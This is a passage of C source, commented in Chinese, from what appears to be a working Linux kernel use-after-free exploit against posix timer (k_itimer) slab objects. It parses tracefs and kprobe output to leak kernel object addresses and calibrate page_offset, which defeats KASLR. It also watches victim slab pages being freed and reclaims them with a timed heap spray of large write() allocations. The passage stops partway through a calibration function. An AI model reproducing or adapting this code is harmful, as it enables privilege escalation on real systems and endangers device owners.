/* 单次 ts_pump 对每个 CPU 最多连续读几轮（每轮 TS_BUF），够把 backlog 排空 */
#define TS_DRAIN 16

struct trace_stream {
	int ncpu;
	int fd[TS_MAX_CPU];
	char buf[TS_MAX_CPU][TS_BUF];
	size_t len[TS_MAX_CPU];
};

struct trace_match {
	uint64_t pfn;		/* victim slab page (order-1 base) */
	/*
	 * trace 文本前缀里的 pid 是 current->pid，也就是**线程** tid（不是 tgid）。
	 * 进程里只要有别的线程（.so 跑在 app 进程里时必然如此），
	 * getpid() 就永远匹配不上 -> alloc_seen 恒 0 -> 每轮误判 page_miss。
	 * 所以这个字段必须填 gettid()，见 line_pid() 的注释。
	 */
	int pid;
	int free_seen;
	int free_cpu;
	int alloc_seen;
	int alloc_order;
	int kma_seen;
	uint64_t kma_bytes;
	char free_line[192];
	char alloc_line[192];
	char kma_line[192];
	/* 诊断用：第一条「不匹配」的 mm_page_alloc，miss 时打出来定位 pid/事件问题 */
	char alloc_sample[192];
	/*
	 * 诊断用计数：miss 时区分「事件根本没到」/「到了但不是我们的」/「我们
	 * 的分配落在别的 pfn」。alloc_n 是总条数，self_n 是 pid==self 的条数，
	 * base_n 是 pfn==victim 的条数（任意 pid），self_line 记第一条 self 的原文。
	 */
	int alloc_n;
	int self_n;
	int base_n;
	char self_line[192];
	/*
	 * 诊断用：self 事件的 order 直方图 + 第一条 order>=1 的原文。
	 * self_ord1 == 0 就说明 7808 字节 write() 在本机根本没走 order-1 的
	 * kmalloc-8k（那 6000 条 order=0 GFP_USER 是用户页，不是 slab 页），
	 * 整条「抢 order-1 页」的前提要重做，而不是继续调时序。
	 */
	int self_ord[4];
	char self_hi_line[192];
	/* 诊断用：全网 order>=1 分配条数（不管是谁），判断「有没有人吃 order-1 页」 */
	int ord1_any;
};

static struct trace_stream g_ts;
static int g_kma_armed;

static int ts_open(struct trace_stream *ts)
{
	int opened = 0;

	ts->ncpu = cpu_count();
	if (ts->ncpu < 1)
		ts->ncpu = 1;
	if (ts->ncpu > TS_MAX_CPU)
		ts->ncpu = TS_MAX_CPU;
	for (int cpu = 0; cpu < ts->ncpu; cpu++) {
		char path[128];
		snprintf(path, sizeof(path), TRACE "/per_cpu/cpu%d/trace_pipe", cpu);
		ts->fd[cpu] = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
		ts->len[cpu] = 0;
		if (ts->fd[cpu] >= 0)
			opened++;
	}
	return opened;
}

static void ts_close(struct trace_stream *ts)
{
	for (int cpu = 0; cpu < ts->ncpu; cpu++) {
		if (ts->fd[cpu] >= 0) {
			close(ts->fd[cpu]);
			ts->fd[cpu] = -1;
		}
		ts->len[cpu] = 0;
	}
	ts->ncpu = 0;
}

static void copy_line(char *dst, size_t cap, const char *src)
{
	size_t n = strlen(src);
	if (n >= cap)
		n = cap - 1;
	memcpy(dst, src, n);
	dst[n] = 0;
}

/*
 * trace 文本行以 "<comm>-<pid> [cpu] ..." 开头。mm_page_alloc 的 trace_entry.pid
 * 是触发这次分配的 current->pid —— 对多线程进程来说这是 **tid**，不是 tgid。
 * 喷涂发生在调用本函数的那个线程的 write() 里，所以判据必须是 gettid()：
 * 用 getpid() 在「页面归属进程里有 Java 线程」这种常见场景下永远匹配不上
 * （实测 logs 里 alloc_seen 恒 0、每轮 page_miss，但 writes 全成功）。
 * 用 tid 同样能排除其它任务在同一 PFN 上的无关分配。
 * （不能用 kmalloc 的 ptr 做唯一判据：trace 文本里的 %p 在没开
 *  no_hash_pointers 的内核上会打印成哈希值。）
 */
static int line_pid(const char *line)
{
	/*
	 * 文本前缀格式是 "<comm>-<pid> [cpu] ..."（pid 左对齐，comm 里可能有 '-'）。
	 * 从第一个 '[' 往前退：跳过空格、数字，再要求一个 '-'。
	 */
	const char *br = strchr(line, '[');
	const char *p, *end;

	if (!br)
		return -1;
	p = br;
	while (p > line && (p[-1] == ' ' || p[-1] == '\t'))
		p--;
	end = p;
	while (p > line && p[-1] >= '0' && p[-1] <= '9')
		p--;
	if (p == end || p == line || p[-1] != '-')
		return -1;
	return (int)strtol(p, NULL, 10);
}

static void ts_scan_line(struct trace_match *m, const char *line, int cpu)
{
	if (!m->free_seen && strstr(line, "mm_page_free:") && pfn_in_line(line, m->pfn)) {
		m->free_seen = 1;
		m->free_cpu = cpu;
		copy_line(m->free_line, sizeof(m->free_line), line);
	}
	if (strstr(line, "mm_page_alloc:")) {
		int is_base = pfn_in_line(line, m->pfn);
		int is_self = m->pid > 0 && line_pid(line) == m->pid;

		m->alloc_n++;
		if (is_base)
			m->base_n++;
		{
			const char *ap = strstr(line, "order=");
			if (ap && atoi(ap + 6) >= 1)
				m->ord1_any++;
		}
		if (is_self) {
			const char *op = strstr(line, "order=");
			int od = op ? atoi(op + 6) : -1;

			m->self_n++;
			if (od >= 0 && od < 4)
				m->self_ord[od]++;
			if (od >= 1 && !m->self_hi_line[0])
				copy_line(m->self_hi_line, sizeof(m->self_hi_line), line);
			if (!m->self_line[0])
				copy_line(m->self_line, sizeof(m->self_line), line);
		}
		/* 诊断：留住第一条 mm_page_alloc（哪怕不匹配），miss 时原样打印 */
		if (!m->alloc_sample[0])
			copy_line(m->alloc_sample, sizeof(m->alloc_sample), line);
		if (!m->alloc_seen && is_base && is_self) {
			const char *p = strstr(line, "order=");
			m->alloc_seen = 1;
			m->alloc_order = p ? atoi(p + 6) : -1;
			copy_line(m->alloc_line, sizeof(m->alloc_line), line);
		}
	}
	/*
	 * kmalloc 文本形如:
	 *   kmalloc: call_site=0x... ptr=0x... bytes_req=... bytes_alloc=...
	 * ptr 可能是哈希值；匹配得上就当作额外的 order/bytes 证据，匹配不上
	 * 也不影响 alloc_seen 的判定。
	 */
	if (!m->kma_seen && strstr(line, "kmalloc") && strstr(line, "ptr=0x")) {
		const char *p = strstr(line, "ptr=0x");
		char *end = NULL;
		unsigned long long ptr = strtoull(p + 6, &end, 16);
		if (end != p + 6 && (ptr >> 48) == 0xffff) {
			uint64_t pfn = object_pfn((uint64_t)ptr);
			if (pfn == m->pfn) {
				const char *b = strstr(line, "bytes_alloc=");
				m->kma_seen = 1;
				m->kma_bytes = b ? strtoull(b + 12, NULL, 10) : 0;
				copy_line(m->kma_line, sizeof(m->kma_line), line);
			}
		}
	}
}

/* 把 ts->buf[cpu] 里已完整的行送给 ts_scan_line，尾部不完整的留下 */
static void ts_feed(struct trace_stream *ts, struct trace_match *m, int cpu)
{
	char *base = ts->buf[cpu];
	size_t off = 0, rem;
	char *nl;

	while (off < ts->len[cpu] &&
	       (nl = memchr(base + off, '\n', ts->len[cpu] - off))) {
		*nl = 0;
		ts_scan_line(m, base + off, cpu);
		off = (size_t)(nl - base) + 1;
	}
	rem = ts->len[cpu] - off;
	if (rem && off)
		memmove(base, base + off, rem);
	ts->len[cpu] = rem;
}

/*
 * 每次 pump 必须把 ring 排空，不能只读一次 8KB。
 *
 * 预喷涂是 4000 次 8K 写，等于 4000 条 mm_page_alloc；旧实现每 64 次写
 * 只 read() 一次（上限 TS_BUF），产 64*~200B=12.8KB 而只消费 8KB，
 * 每轮净落后 ~5KB。4000 次写完，backlog 超过单 CPU ring（2MB/8=256KB），
 * ring 一旦被覆盖，**free 之后第一笔 order-1 分配那条记录正好是最先被
 * 冲掉的**——页其实抢到了，hit 却恒为 0。这也是为什么 calib 里
 * mine=127（那边是扫 trace 文件、不丢行）而这里 alloc_seen 一直是 0。
 */
static void ts_pump(struct trace_stream *ts, struct trace_match *m)
{
	for (int cpu = 0; cpu < ts->ncpu; cpu++) {
		if (ts->fd[cpu] < 0)
			continue;
		/* 排空：直到 read() 返回 0/EAGAIN，或本轮读够 TS_DRAIN 次 */
		for (int k = 0; k < TS_DRAIN; k++) {
			ssize_t n;

			if (ts->len[cpu] >= TS_BUF - 1) {
				/* 单行过长：丢掉前一半，保留尾部，避免缓冲溢出 */
				memmove(ts->buf[cpu], ts->buf[cpu] + TS_BUF / 2,
					TS_BUF / 2 - 1);
				ts->len[cpu] = TS_BUF / 2 - 1;
			}
			n = read(ts->fd[cpu], ts->buf[cpu] + ts->len[cpu],
				 TS_BUF - 1 - ts->len[cpu]);
			if (n <= 0)
				break;
			ts->len[cpu] += (size_t)n;
			ts->buf[cpu][ts->len[cpu]] = 0;
			ts_feed(ts, m, cpu);
		}
	}
}

/*
 * want_free=1 等 mm_page_free；want_free=0 等回收命中。
 *
 * 这里用 poll() 等 trace_pipe 可读，而不是 nanosleep(poll_ms)：free 事件
 * 写进 ring buffer 后 poll 立刻返回，父进程可以在 victim 页还挂在 buddy
 * free_area 头部时就发第一次 8KB 分配。用 10ms 睡眠的话，这 10ms 足够
 * 别的 CPU/任务把页拿走，命中率会明显下降。
 */
static int ts_wait(struct trace_stream *ts, struct trace_match *m,
		   int timeout_ms, int poll_ms, int want_free)
{
	struct pollfd pfd[TS_MAX_CPU];
	struct timespec t0, tn;
	int tmo = poll_ms > 0 ? poll_ms : 1;

	clock_gettime(CLOCK_MONOTONIC, &t0);
	for (;;) {
		int nf = 0;
		long elapsed;
		ts_pump(ts, m);
		if (want_free) {
			if (m->free_seen)
				return 0;
		} else if (m->alloc_seen || m->kma_seen) {
			return 0;
		}
		clock_gettime(CLOCK_MONOTONIC, &tn);
		elapsed = (tn.tv_sec - t0.tv_sec) * 1000L +
			  (tn.tv_nsec - t0.tv_nsec) / 1000000L;
		if (elapsed >= timeout_ms)
			return -1;
		for (int cpu = 0; cpu < ts->ncpu; cpu++) {
			if (ts->fd[cpu] < 0)
				continue;
			pfd[nf].fd = ts->fd[cpu];
			pfd[nf].events = POLLIN;
			pfd[nf].revents = 0;
			nf++;
		}
		if (nf > 0) {
			poll(pfd, (nfds_t)nf, tmo);
		} else {
			struct timespec nap = { .tv_nsec = (long)tmo * 1000000L };
			nanosleep(&nap, NULL);
		}
	}
}

/* 读回 enable 文件：写成功不等于事件真的生效（tracefs 可能保持 soft-disabled） */
static int event_enabled(const char *path)
{
	char v[8] = { 0 };
	int fd = open(path, O_RDONLY | O_CLOEXEC);
	ssize_t n;

	if (fd < 0)
		return -1;
	n = read(fd, v, sizeof(v) - 1);
	close(fd);
	if (n <= 0)
		return -1;
	return v[0] == '1';
}

/*
 * phase 4 之前调用：arm 事件、清 buffer、打开 trace_pipe，再放 exec 继续。
 * 这样 exec/退出过程中产生的 mm_page_free 不会被 trace_off_on() 清掉。
 */
static int reclaim_trace_begin(void)
{
	int rc = 0;

	/*
	 * 4MB（8 核 ≈ 512KB/CPU ≈ 2500 条）而不是 2MB：预喷涂 4000 条
	 * mm_page_alloc 全在同一颗 CPU 上，2MB 时单 CPU 只有 256KB，
	 * 读取端稍慢一拍就会覆盖掉「free 之后第一笔分配」那条记录。
	 */
	write_file(TRACE "/buffer_size_kb", "4096\n");
	trigger_cmd("enable_event:kmem:mm_page_alloc\n");
	trigger_cmd("enable_event:kmem:mm_page_free\n");

	g_kma_armed = 0;
	/*
	 * 过滤窗口跟着几何走：4K 页时正好是 4096..32768（与旧常量一致），
	 * 覆盖 skb head 的 7808/8192 以及 order-1/order-2 的邻近桶。
	 */
	{
		char filter[96];

		snprintf(filter, sizeof(filter),
			 "bytes_req >= %u && bytes_req <= %u\n",
			 KO_SLAB_SIZE / 2u, KO_SLAB_SIZE * 4u);
		if (!write_file(TRACE "/events/kmem/kmalloc/filter", filter) &&
		    !write_file(TRACE "/events/kmem/kmalloc/enable", "1\n") &&
		    event_enabled(TRACE "/events/kmem/kmalloc/enable") == 1)
			g_kma_armed = 1;
		else
			dprintf(STDOUT_FILENO, "[trace] kmalloc verify unavailable errno=%d\n", errno);
	}

	if (trace_off_on() || kick_rss())
		rc = -1;
	if (!ts_open(&g_ts)) {
		dprintf(STDOUT_FILENO, "[trace] trace_pipe open failed errno=%d\n", errno);
		rc = -1;
	}
	dprintf(STDOUT_FILENO, "[trace] reclaim buffer=4MB kmalloc_verify=%d cpus=%d\n",
		g_kma_armed, g_ts.ncpu);
	return rc;
}

static void reclaim_trace_end(void)
{
	ts_close(&g_ts);
	write_file(TRACE "/tracing_on", "0\n");
	if (g_kma_armed) {
		write_file(TRACE "/events/kmem/kmalloc/enable", "0\n");
		write_file(TRACE "/events/kmem/kmalloc/filter", "0\n");
		g_kma_armed = 0;
	}
	quiet_reclaim_trace();
}

static int cpu_count(void)
{
	char buf[128];
	char *p;
	int fd, n = 0;
	ssize_t got;
	memset(buf, 0, sizeof(buf));
	fd = open("/sys/devices/system/cpu/present", O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return 8;
	got = read(fd, buf, sizeof(buf) - 1);
	close(fd);
	if (got <= 0)
		return 8;
	for (p = buf; *p; ) {
		int v = 0;
		if (*p < '0' || *p > '9') {
			p++;
			continue;
		}
		while (*p >= '0' && *p <= '9')
			v = v * 10 + (*p++ - '0');
		if (v + 1 > n)
			n = v + 1;
	}
	if (n < 1)
		return 8;
	return n > 16 ? 16 : n;
}

static int pin_cpu(int cpu)
{
	cpu_set_t set;
	CPU_ZERO(&set);
	CPU_SET(cpu, &set);
	return sched_setaffinity(0, sizeof(set), &set);
}

/*
 * E3：raw trace 缓冲区跨函数复用。
 *
 * collect_armed / leak_task 在同一轮里先后读取 per-CPU raw trace，
 * 原先各自 malloc(4~8MB) 再 free，反复申请/归还大块内存：既扩大了 malloc 失败面
 * （见 E2），也在内存压力时产生额外抖动。
 * 统一用一块按需增长的全局缓冲，首次按需 realloc，之后复用。
 *
 * 约束：调用方不得跨调用持有返回指针，且不得重入。当前调用链全部在 main 线程
 * 串行执行（leak_task → collect_armed），彼此不嵌套，满足该约束。
 */
static uint8_t *g_rawbuf;static size_t g_rawcap;

static uint8_t *raw_buf(size_t need)
{
	uint8_t *p;
	if (g_rawcap >= need)
		return g_rawbuf;
	p = realloc(g_rawbuf, need);
	if (!p) {
		dprintf(STDOUT_FILENO, "[raw] grow to %zu failed (cap=%zu)\n", need, g_rawcap);
		return NULL;
	}
	g_rawbuf = p;
	g_rawcap = need;
	return g_rawbuf;
}

/*
 * armed timer 的 k_itimer 指针直接从隔离窗口里取：
 *   - dummy timer 的记录已被 trace_reset_window() 清掉，窗口里只剩 armed 那一条
 *     do_timer_create 的 k_itimer 分配；
 *   - 再用 trace_entry.pid 过滤，CPU0 上其它线程的 timer_create 不会混进来。
 * 不再假设 "第 1025 条记录就是 armed"（这个假设在 6.12.58 上已经证明不可靠）。
 */
static int collect_armed(int want_tid, int *count, uint64_t *chosen)
{
	/* E3：复用全局 raw 缓冲；读取上限与旧 collect_nth 一致，避免被后段噪声截断 */
	uint8_t *buf = raw_buf(8U << 20);
	size_t used = 0;
	uint8_t needle[8];
	uint64_t site = slide_addr(TIMER_LINK);
	int fd, n = 0;
	if (!buf)
		return -1;
	memcpy(needle, &site, 8);
	*chosen = 0;
	fd = open(TRACE "/per_cpu/cpu0/trace_pipe_raw", O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return -1;
	alarm(2);
	while (used + 4096 < (8U << 20)) {
		ssize_t got = read(fd, buf + used, (8U << 20) - used);
		if (got <= 0)
			break;
		used += (size_t)got;
	}
	alarm(0);
	close(fd);
	/*
	 * 记录布局（与 calib/leak 一致）：
	 *   buf[i]     = call_site
	 *   buf[i+8]   = ptr
	 *   buf[i+24]  = bytes_alloc（6.13+ 记录在 ptr 之后多了 __data_loc name，
	 *                该位置变成 bytes_req；posix_timers_cache 的 object_size
	 *                与 s->size 都等于 sizeof(struct k_itimer)，两种布局等价）
	 * trace_entry.pid 在 call_site 前 4 字节（trace_entry 偏移 4）。
	 */
	for (size_t i = 4; i + 32 <= used; i++) {
		uint64_t ptr, req;
		int owner;
		if (memcmp(buf + i, needle, 8))
			continue;
		memcpy(&owner, buf + i - 4, 4);
		if (owner != want_tid)
			continue;
		memcpy(&ptr, buf + i + 8, 8);
		memcpy(&req, buf + i + 24, 8);
		if (req != KITIMER_SIZE || (ptr >> 48) != 0xffff || (ptr & 7))
			continue;
		*chosen = ptr;
		n++;
	}
	/*
	 * 失败取证：collect_armed 的三个过滤条件（call_site / trace_entry.pid /
	 * bytes_req）任一不成立都是 captured=0，日志上完全分不出来。这里在
	 * n==0 时再扫两遍，把"有 site 没 pid/req"和"有 req 没 site"分别列出来：
	 *   - 只有 site-hit（req/pid 不对） -> 尺寸或 pid 假设错了；
	 *   - 只有 req-hit（site 不对）     -> TIMER_LINK 偏移与本内核不符；
	 *   - 两者都为 0                     -> 窗口里压根没有这个 size 的记录，
	 *                                      即事件没在记录（enable=? 的坑）。
	 */
	if (n == 0) {
		int site_hits = 0, req_hits = 0;
		for (size_t i = 4; i + 32 <= used && site_hits < 3; i++) {
			uint64_t ptr, req;
			int owner;
			if (memcmp(buf + i, needle, 8))
				continue;
			memcpy(&owner, buf + i - 4, 4);
			memcpy(&ptr, buf + i + 8, 8);
			memcpy(&req, buf + i + 24, 8);
			site_hits++;
			dprintf(STDOUT_FILENO,
				"[uaf] dbg site-hit pid=%d(want %d) req=%#" PRIx64
				"(want %#" PRIx64 ") ptr=%#" PRIx64 "\n",
				owner, want_tid, req, (uint64_t)KITIMER_SIZE, ptr);
		}
		for (size_t i = 4; i + 32 <= used && req_hits < 3; i++) {
			uint64_t ptr, req, s2;
			int owner;
			memcpy(&req, buf + i + 24, 8);
			if (req != KITIMER_SIZE)
				continue;
			memcpy(&ptr, buf + i + 8, 8);
			if ((ptr >> 48) != 0xffff || (ptr & 7))
				continue;
			memcpy(&s2, buf + i, 8);
			if (!memcmp(&s2, needle, 8))
				continue;
			memcpy(&owner, buf + i - 4, 4);
			req_hits++;
			dprintf(STDOUT_FILENO,
				"[uaf] dbg req-hit site=%#" PRIx64 "(want %#" PRIx64
				") pid=%d ptr=%#" PRIx64 "\n",
				s2, site, owner, ptr);
		}
		if (!site_hits && !req_hits)
			dprintf(STDOUT_FILENO,
				"[uaf] dbg none: no record with req=%#" PRIx64
				" and none at want_site in %zu bytes (event not recording)\n",
				(uint64_t)KITIMER_SIZE, used);
	}
	/* E3：缓冲由 raw_buf 持有，不在此释放 */
	*count = n;
	g_all_n = n;
	uint64_t chosen_pfn = *chosen ?
		(object_pfn(*chosen + KITIMER_NODE) & ~(uint64_t)(KO_SLAB_PFNS - 1u)) : 0;
	dprintf(STDOUT_FILENO,
		"[uaf] captured=%d chosen=%#" PRIx64 " pfn=%#" PRIx64 " raw=%zu tid=%d\n",
		n, *chosen, chosen_pfn, used, want_tid);
	/* 这次 attempt 如果死在 waitpid，至少让 captured/chosen 落盘可查 */
	log_sync();
	/* 隔离窗口里正常只有一条；多了/少了说明 truncate 或过滤没生效，不能猜。 */
	return n == 1 ? 0 : -1;
}

/*
 * ---- page_offset 现场标定 ----
 *
 * 关系：slab_va = page_offset + (pfn << PAGE_SHIFT)。让本线程自己创建一批
 * timer，在同一个 trace 窗口里同时拿到：
 *   - kmem_cache_alloc 的对象地址（按 sizeof(struct k_itimer) 过滤，不依赖
 *     slide，因此本步不需要 --slide）；
 *   - mm_page_alloc 的 order-1 pfn（文本 trace，按本线程 pid 过滤）。
 * 再用 calib_solve_lmap() 反解。这是 page_offset 的唯一来源：它不接受
 * 命令行或 JSON 输入，也没有默认值，标不出来调用方直接退出。
 *
 * 只在“4K 页 + k_itimer order-1（8K）”几何下成立；返回 0 = 失败。失败的
 * 常见原因：kmem tracepoint 被 ROM 关掉、cache 里本来就有大量空闲对象
 * 导致新页太少、或 tracefs 不可写。
 */
#define CALIB_TIMERS 4096
#define CALIB_MIN_SCORE 8

static int cmp_u64_asc(const void *a, const void *b)
{
	uint64_t x = *(const uint64_t *)a;
	uint64_t y = *(const uint64_t *)b;

	return x < y ? -1 : x > y;
}

/* 从 trace 文本里收集本线程的 order-1 mm_page_alloc pfn，排序去重 */
struct trace_scan {
	size_t lines, alloc, order1, mine;
};

/*
 * 扫一遍 trace，收 mm_page_alloc 的 order=1 pfn。
 * need_tid=1 只收本线程（正常路径）；need_tid=0 放宽到"带 __GFP_ACCOUNT 的
 * order=1"——posix_timers 是 SLAB_ACCOUNT 缓存，它的 slab 页必然带
 * __GFP_ACCOUNT（实测 6.18：xring_plant-6000 ... pfn=0x100128e order=1 ...
 * __GFP_ACCOUNT）。comm/pid 前缀解析对不上时这条兜底能把数据捞回来。
 */
static size_t collect_order1_pass(uint64_t **out, int me, int need_tid,
				  struct trace_scan *st)
{
	uint64_t *v = NULL;
	size_t n = 0, cap = 0, w, wl;
	char line[512], want[16];
	FILE *f = fopen(TRACE "/trace", "r");

	*out = NULL;
	if (!f)
		return 0;
	/* victim slab 块的 order 随页大小/机型变，不能写死 order=1 */
	(void)snprintf(want, sizeof(want), "order=%u", KO_KITIMER_SLAB_ORDER);
	wl = strlen(want);
	while (fgets(line, sizeof(line), f)) {
		char *p;
		uint64_t pfn;

		st->lines++;
		if (!strstr(line, "mm_page_alloc:"))
			continue;
		st->alloc++;
		p = strstr(line, want);
		if (!p || (p[wl] >= '0' && p[wl] <= '9'))
			continue;
		st->order1++;
		if (need_tid) {
			if (line_pid(line) != me)
				continue;
			st->mine++;
		} else if (!strstr(line, "__GFP_ACCOUNT")) {
			continue;
		}
		p = strstr(line, "pfn=");
		if (!p)
			continue;
		errno = 0;
		pfn = strtoull(p + 4, NULL, 16);
		if (errno || !pfn)
			continue;
		if (n == cap) {
			size_t nc = cap ? cap * 2 : 128;
			uint64_t *nv = realloc(v, nc * sizeof(*nv));

			if (!nv)
				break;
			v = nv;
			cap = nc;
		}
		v[n++] = pfn;
	}
	fclose(f);
	if (!n) {
		free(v);
		return 0;
	}
	qsort(v, n, sizeof(*v), cmp_u64_asc);
	w = 1;
	for (size_t i = 1; i < n; i++)
		if (v[i] != v[w - 1])
			v[w++] = v[i];
	*out = v;
	return w;
}

/*
 * allow_relaxed: 只有 kprobe 路径（本机 trace 的 comm/pid 前缀解析不确定）
 * 才允许放宽到"__GFP_ACCOUNT"。老的非 kprobe 路径传 0，行为与改动前一致：
 * 严格按本线程 pid 过滤，扫不到就是扫不到，不会混入别的进程的分配。
 */
static size_t calib_collect_order1_pfns(uint64_t **out, int allow_relaxed)
{
	struct trace_scan st;
	int me = (int)syscall(SYS_gettid);
	size_t n;

	memset(&st, 0, sizeof(st));
	n = collect_order1_pass(out, me, 1, &st);
	if (allow_relaxed && n < 16) {
		/* 严格匹配明显偏少（正常应有上百条）：放宽一次，取更大的那批 */
		struct trace_scan st2;
		uint64_t *alt = NULL;
		size_t nr;

		memset(&st2, 0, sizeof(st2));
		nr = collect_order1_pass(&alt, me, 0, &st2);
		dprintf(STDOUT_FILENO,
			"[calib] trace scan: lines=%zu alloc=%zu order1=%zu mine=%zu relaxed=%zu\n",
			st.lines, st.alloc, st.order1, st.mine, nr);
		if (nr > n) {
			free(*out);
			*out = alt;
			n = nr;
		} else {
			free(alt);
		}
		return n;
	}
	dprintf(STDOUT_FILENO,
		"[calib] trace scan: lines=%zu alloc=%zu order1=%zu mine=%zu\n",
		st.lines, st.alloc, st.order1, st.mine);
	return n;
}

/* 读 events/kmem/<name>/enable：只有 "1" 才算真的在记录（X=soft-disabled, +=soft mode） */
static int read_enable_state(const char *name, char *buf, size_t len)
{
	char path[192];
	int fd;
	ssize_t n;

	if (!buf || len < 2)
		return -1;
	buf[0] = '?';
	buf[1] = '\0';
	snprintf(path, sizeof(path), TRACE "/events/kmem/%s/enable", name);
	fd = open(path, O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return -1;
	n = read(fd, buf, len - 1);
	close(fd);
	if (n <= 0)
		return -1;
	buf[n] = '\0';
	buf[strcspn(buf, "\r\n")] = '\0';
	return 0;
}

/*
 * 给标定窗口开 mm_page_alloc：直写 + 回读，粘不住再退 rss_stat 触发器。
 * 原代码只 trigger_cmd("enable_event:...") 就完事，触发器要 rss_stat 真的
 * emit 才会执行，单页 touch 命中率约 1/64，开了等于没开。
 */
static int arm_page_alloc_calib(void)
{
	char v[16];
	int err;

	err = write_file(TRACE "/events/kmem/mm_page_alloc/enable", "1\n");
	(void)read_enable_state("mm_page_alloc", v, sizeof(v));
	if (!err && v[0] == '1' && v[1] == '\0') {
		dprintf(STDOUT_FILENO, "[calib] mm_page_alloc armed=direct (enable=%s)\n", v);
		return 0;
	}
	dprintf(STDOUT_FILENO,
		"[calib] mm_page_alloc direct arm %s (enable=%s), fallback to trigger\n",
		err ? "failed" : "did not stick", v);
	if (trigger_cmd("enable_event:kmem:mm_page_alloc\n"))
		return -1;
	kick_rss();			/* 512 页：保证 rss_stat 跨阈值，触发器才会跑 */
	(void)read_enable_state("mm_page_alloc", v, sizeof(v));
	/*
	 * enable 节点不可读写（只放开 trigger 的 ROM）或触发器还没被 emit，
	 * 都不算失败：下面紧跟的 page_alloc_window() 自检才是真实判据。
	 */
	if (!(v[0] == '1' && v[1] == '\0'))
		dprintf(STDOUT_FILENO,
			"[calib] mm_page_alloc trigger armed (enable=%s), verify by records\n", v);
	else
		dprintf(STDOUT_FILENO, "[calib] mm_page_alloc armed=trigger (enable=%s)\n", v);
	return 0;
}

/* 数窗口内 mm_page_alloc 记录（不按 tid 过滤，仅用于自检/报错） */
static size_t count_page_alloc_records(size_t *n_order1)
{
	FILE *f = fopen(TRACE "/trace", "r");
	char line[512], want[16];
	size_t n = 0, n1 = 0, wl;

	if (n_order1)
		*n_order1 = 0;
	if (!f)
		return 0;
	(void)snprintf(want, sizeof(want), "order=%u", KO_KITIMER_SLAB_ORDER);
	wl = strlen(want);
	while (fgets(line, sizeof(line), f)) {
		char *p;

		if (!strstr(line, "mm_page_alloc:"))
			continue;
		n++;
		p = strstr(line, want);
		if (p && !(p[wl] >= '0' && p[wl] <= '9'))
			n1++;
	}
	fclose(f);
	if (n_order1)
		*n_order1 = n1;
	return n;
}

/* 跑一个短窗口，返回窗口内 mm_page_alloc 记录数（顺带统计 order=1） */
static size_t page_alloc_window(size_t *n_order1)
{
	trace_reset_window();
	write_file(TRACE "/tracing_on", "1\n");
	kick_rss();
	usleep(20000);
	write_file(TRACE "/tracing_on", "0\n");
	return count_page_alloc_records(n_order1);
}

/* 直写 enable 可能"假成功"（soft-mode 残留），自检失败时强制走 trigger 再试 */
static int force_trigger_page_alloc(void)
{
	char v[16];

	if (trigger_cmd("enable_event:kmem:mm_page_alloc\n"))
		return -1;
	kick_rss();
	(void)read_enable_state("mm_page_alloc", v, sizeof(v));
	return (v[0] == '1' && v[1] == '\0') ? 0 : -1;
}

/*
 * kprobe 变体的 page_offset 标定（KO_TIMER_ALLOC_PROBE_OFF != 0）。
 *
 * 原来这里直接 return 0（"kprobe 变体没有 kmem_cache_alloc 记录，标定无从谈起"），
 * 等于在 kprobe profile 上 exploit 永远起不来。其实只是换了个取 timer 指针的方法：
 *   - timer 指针：kprobe_leak_timer_ptrs() 读 do_timer_create+<off> 的 %x19；
 *   - order-1 pfn：仍是 mm_page_alloc 文本 trace（与 calib.c calibrate-b 同源）。
 * 两条记录落在同一窗口就能反解，和主路径完全一样。
 */
static uint64_t calibrate_page_offset_kprobe(void)
{
	struct kprobe_session sess;
	struct sigevent sev;
	timer_t *ids = NULL;
	uint64_t *ptrs = NULL, *pages = NULL, *pfns = NULL;
	size_t n_pfns = 0, n_pages = 0, n_all = 0, n_1 = 0;
	uint64_t base = 0, score = 0;
	long tid = (long)syscall(SYS_gettid);
	int got = 0, made, round;

	disarm();			/* 清上一轮残留的 trigger / enable */
	write_file(TRACE "/buffer_size_kb", "65536\n");
	if (arm_page_alloc_calib())
		goto out;

	/* 自检：先证明会落记录，再花 CALIB_TIMERS 个 timer */
	n_all = page_alloc_window(&n_1);
	if (!n_all) {
		/* soft-mode 残留时直写"假成功"：强制走 trigger 再自检一次 */
		(void)force_trigger_page_alloc();
		n_all = page_alloc_window(&n_1);
	}
	if (!n_all) {
		dprintf(STDOUT_FILENO,
			"[calib] error: mm_page_alloc is not recording, page_offset unavailable\n");
		goto out;
	}
	dprintf(STDOUT_FILENO, "[calib] selftest page_alloc=%zu (order1=%zu)\n", n_all, n_1);

	ptrs = calloc(CALIB_TIMERS, sizeof(*ptrs));
	ids = calloc(CALIB_TIMERS, sizeof(*ids));
	if (!ptrs || !ids)
		goto out;
	memset(&sev, 0, sizeof(sev));
	sev.sigev_notify = SIGEV_NONE;

	/*
	 * 必须自己控制时序，不能直接用 kprobe_leak_timer_ptrs()：
	 * 它内部靠 kprobe_enable() 的单页 touch_rss() 去拉 enable_event 触发器，
	 * 而 rss_stat_throttled() 每 64 次才 emit 一次，1/64 概率打不中，
	 * 结果 kprobe 记录有 4096 条、mm_page_alloc 一条都没有（实测 6.18 机型）。
	 * 所以：kprobe 事件装好 -> 512 页 kick 保证触发器执行 -> 清掉 kick 自己的记录
	 * -> 再创建 timer。kick 之后不再写 trigger 文件，rss_stat 也保持开启。
	 */
	for (round = 0; round < 2 && !n_pfns; round++) {
		if (kprobe_timer_probe_begin(&sess)) {
			dprintf(STDOUT_FILENO, "[calib] error: kprobe setup failed\n");
			goto out;
		}
		kick_rss();		/* 512 页：保证 rss_stat 跨阈值、触发器必执行 */
		/* kick 会顺手关掉 rss_stat，重新打开，让触发器保持"热" */
		write_file(TRACE "/events/kmem/rss_stat/enable", "1\n");
		trace_reset_window();	/* 丢掉 kick 自己产生的 order-0 记录 */
		made = 0;
		for (int i = 0; i < CALIB_TIMERS; i++) {
			if (timer_create(CLOCK_THREAD_CPUTIME_ID, &sev, &ids[i]))
				break;
			made++;
		}
		/*
		 * 必须先读 mm_page_alloc：kprobe_timer_probe_collect() 末尾会
		 * kprobe_disable()，也就是往 kprobe_events 写 "-:group/event"，
		 * 内核移除 trace event 时会复位 trace buffer。实测顺序反了以后
		 * 再读只剩 12 行文件头（lines=12 alloc=0），pfn 永远拿不到。
		 */
		(void)write_file(TRACE "/tracing_on", "0\n");
